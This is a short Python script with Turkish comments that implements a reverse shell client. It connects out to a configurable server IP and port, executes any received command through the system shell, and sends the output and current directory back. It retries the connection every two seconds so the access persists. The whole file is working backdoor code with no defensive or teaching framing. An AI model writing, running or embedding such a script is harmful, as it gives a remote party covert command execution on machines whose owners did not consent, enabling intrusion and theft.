import socket
import os
import subprocess
import time

SERVER_IP = "127.0.0.1"  # Buraya sunucu IP'sini yazın
SERVER_PORT = 15555       # Sunucu ile aynı port olmalı

while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((SERVER_IP, SERVER_PORT))

        while True:
            data = s.recv(1024)

            if not data:
                break

            command = data.decode("utf-8")

            if command[:2] == "cd":
                try:
                    os.chdir(command[3:])
                    s.send(os.getcwd().encode("utf-8"))
                except FileNotFoundError:
                    s.send("File Not Found".encode("utf-8"))
            elif command == "quit":
                s.close()
                break
            else:
                if len(command) > 0:
                    cmd = subprocess.Popen(
                        command,
                        shell=True,
                        stdin=subprocess.PIPE,
                        stdout=subprocess.PIPE,
                        stderr=subprocess.PIPE
                    )

                    output = cmd.stdout.read() + cmd.stderr.read()
                    try:
                        output_str = output.decode("utf-8", errors="replace")
                    except:
                        output_str = str(output)

                    location = os.getcwd()
                    s.send(str.encode(output_str + "\n" + location, encoding="utf-8"))

    except Exception:
        time.sleep(2)
